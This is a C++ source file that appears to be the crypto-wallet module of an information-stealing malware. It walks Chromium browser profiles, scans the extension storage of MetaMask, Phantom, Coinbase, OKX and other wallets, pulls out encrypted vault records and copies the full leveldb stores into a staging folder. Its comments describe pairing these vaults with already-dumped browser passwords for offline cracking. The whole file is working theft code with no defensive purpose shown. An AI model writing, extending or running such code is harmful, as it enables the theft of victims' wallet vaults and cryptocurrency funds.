#include "collector.hpp"

// ---------- Browser crypto wallets ----------
//
// MetaMask/Phantom/OKX/etc. keep their keyring vault in the extension's
// leveldb (Local Extension Settings/<extid>). The vault JSON is encrypted
// with the *wallet password* (PBKDF2/Argon2), not the browser's os_crypt
// key — so the play is harvest + offline crack, usually pairing with the
// saved browser password the chromium module already dumps. Known IDs label
// the output; a generic catch-all scans every extension for vault-shaped
// records so nothing new in the store slips past.

std::vector<std::vector<std::string>> WALLET_ROWS;

namespace {

struct WalletExt {
    const char* id;
    const char* name;
};

const WalletExt WALLET_EXTS[] = {
    {"nkbihfbeogaeaoehlefnkodbefgpgknn", "metamask"},
    {"bfnaelmomeimhlpmgjnjophhplokolema", "phantom"},
    {"fpklgnaknjamnhepbjekhimfhbodhjke", "coinbase"},
    {"egjidjbpglichdcondbcbdnoolnjijn", "trust"},
    {"fnjhmkhhmkbjkkihndgmmuihglojghkh", "ronin"},
    {"mcohilncbfahbfbmgdjkbpemcciiolgcge", "okx"},
    {"fhbohimaelbohpjbbldcngcnapndodjp", "binance"},
    {"ejbalbakoplchlghecdalmeeeajnimhm", "metamask-flask"},
};

constexpr size_t MAX_DB_FILE = 32u * 1024u * 1024u;
constexpr uint64_t MAX_DIR_TOTAL = 256u * 1024u * 1024u;
constexpr size_t MAX_DIRS = 200;

std::unordered_set<std::string> g_seen_vaults;

std::string ext_name(const std::string& id) {
    for (const auto& e : WALLET_EXTS)
        if (id == e.id) return e.name;
    return "ext-" + id.substr(0, 16);
}

// brace-match the JSON value that follows a "vault" marker in raw leveldb
// bytes. Crude but sufficient: vault blobs are base64+hex, no stray braces.
std::string extract_vault_json(const std::string& blob, size_t marker_pos) {
    size_t brace = blob.find('{', marker_pos);
    if (brace == std::string::npos) return "";
    int depth = 0;
    bool in_string = false;
    for (size_t i = brace; i < blob.size(); ++i) {
        char c = blob[i];
        if (in_string) {
            if (c == '\\') { ++i; continue; }
            if (c == '"') in_string = false;
            continue;
        }
        if (c == '"') in_string = true;
        else if (c == '{') ++depth;
        else if (c == '}') {
            if (--depth == 0) return blob.substr(brace, i - brace + 1);
        }
    }
    return "";
}

int scan_wallet_dir(const std::string& label, const fs::path& leveldb, const fs::path& stage) {
    std::error_code ec;
    if (!fs::is_directory(leveldb, ec)) return 0;
    int found = 0;
    uint64_t dir_total = 0;
    fs::path copy_out = stage / "extra" / "wallets" / label;
    for (fs::directory_iterator it(leveldb, ec), end; it != end && !ec; it.increment(ec)) {
        std::error_code ec2;
        if (!it->is_regular_file(ec2)) continue;
        uint64_t size = it->file_size(ec2);
        if (ec2 || size == 0 || size > MAX_DB_FILE || dir_total + size > MAX_DIR_TOTAL) continue;
        std::ifstream f(it->path(), std::ios::binary);
        if (!f) continue;
        std::string blob((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
        // harvest vault records
        for (size_t pos = blob.find("vault"); pos != std::string::npos;
             pos = blob.find("vault", pos + 1)) {
            std::string vault = extract_vault_json(blob, pos);
            if (vault.size() < 40 || vault.find("salt") == std::string::npos) continue;
            if (g_seen_vaults.count(vault)) continue;
            g_seen_vaults.insert(vault);
            WALLET_ROWS.push_back({label, vault});
            logmsg("wallets/" + label + ": +vault");
            ++found;
        }
        // full leveldb copy for offline work
        fs::create_directories(copy_out / it->path().parent_path().filename(), ec2);
        fs::copy_file(it->path(), copy_out / it->path().parent_path().filename() / it->path().filename(),
                      fs::copy_options::overwrite_existing, ec2);
        if (!ec2) dir_total += size;
    }
    return found;
}

}  // namespace

void write_wallets(const fs::path& stage) {
    std::stable_sort(WALLET_ROWS.begin(), WALLET_ROWS.end(), [](const auto& a, const auto& b) {
        int cmp = natural_cmp(a[0], b[0]);
        return cmp != 0 ? cmp < 0 : natural_cmp(a[1], b[1]) < 0;
    });
    const std::vector<std::string> headers = {"source", "vault"};
    std::string payload = "{\r\n  \"count\": " + std::to_string(WALLET_ROWS.size()) +
                          ",\r\n  \"wallets\": [";
    if (!WALLET_ROWS.empty()) {
        payload += "\r\n";
        for (size_t i = 0; i < WALLET_ROWS.size(); ++i) {
            payload += "    {\r\n";
            for (size_t h = 0; h < headers.size(); ++h) {
                payload += std::string(6, ' ') + json_string(headers[h]) + ": " +
                           json_string(safe_text(WALLET_ROWS[i][h]));
                if (h + 1 < headers.size()) payload += ",";
                payload += "\r\n";
            }
            payload += "    }";
            if (i + 1 < WALLET_ROWS.size()) payload += ",";
            payload += "\r\n";
        }
    }
    payload += "  ]\r\n}\r\n";
    write_json_file(stage / "wallets.json", payload);
    logmsg("wallet vaults: " + std::to_string(WALLET_ROWS.size()));
}

int collect_wallets(const fs::path& stage) {
    try {
        std::error_code ec;
        int found = 0;
        size_t dirs_seen = 0;
        for (const auto& spec : CHROMIUM_SPECS) {
            for (const auto& root : browser_roots_for_spec(spec)) {
                if (!fs::is_directory(root, ec)) continue;
                std::vector<fs::path> profs = profiles(root);
                for (const auto& prof : profs) {
                    fs::path exts = prof / "Local Extension Settings";
                    if (!fs::is_directory(exts, ec)) continue;
                    for (fs::directory_iterator it(exts, ec), end; it != end && !ec; it.increment(ec)) {
                        std::error_code ec2;
                        if (!it->is_directory(ec2)) continue;
                        if (dirs_seen > MAX_DIRS) {
                            logmsg("wallets: dir cap hit");
                            break;
                        }
                        std::string id = it->path().filename().string();
                        ++dirs_seen;
                        fs::path leveldb = it->path() / "leveldb";
                        if (!fs::is_directory(leveldb, ec2)) continue;
                        std::string label = ext_name(id) + "-" +
                                            spec.name + "-" +
                                            prof.filename().string();
                        found += scan_wallet_dir(label, leveldb, stage);
                    }
                }
            }
        }
        return found;
    } catch (...) {
        logmsg("wallets: failed");
        return 0;
    }
}
